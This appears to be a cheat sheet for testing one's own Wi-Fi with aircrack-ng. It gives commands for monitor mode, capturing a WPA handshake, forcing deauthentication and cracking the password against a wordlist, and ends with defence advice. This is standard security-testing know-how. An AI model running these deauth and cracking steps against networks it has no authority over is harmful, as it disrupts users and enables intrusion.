---
description: Test the security of your own Wi-Fi
group: Wi-Fi
aliases: aircrack
---

## Turn on monitor mode
```bash
sudo airmon-ng check kill
sudo airmon-ng start wlan0
```
Stops programs that interfere, then switches the card. It is often called `wlan0mon` afterwards. A VM needs a USB Wi-Fi card.

## See networks nearby
```bash
sudo airodump-ng wlan0mon
```
Shows the address (BSSID), channel and security of each network.

## Capture the handshake of your network
```bash
sudo airodump-ng -c 6 --bssid AA:BB:CC:DD:EE:FF -w capture wlan0mon
```
`-c` is the channel, `-w` the file name. Wait until a device connects and "WPA handshake" appears.

## Make a device reconnect
```bash
sudo aireplay-ng -0 2 -a AA:BB:CC:DD:EE:FF wlan0mon
```
`-0 2` sends two disconnect rounds, `-a` is the access point. Only on your own network: it interrupts real users.

## Test the password
```bash
aircrack-ng -w /usr/share/wordlists/rockyou.txt -b AA:BB:CC:DD:EE:FF capture-01.cap
```
Works only if the password is in the list.

## Go back to normal Wi-Fi
```bash
sudo airmon-ng stop wlan0mon
sudo systemctl restart NetworkManager
```
Needed before you can connect again.

## Detect and defend
Many deauthentication packets are the sign. Use WPA3 or WPA2 with a long random password, and turn on protected management frames.
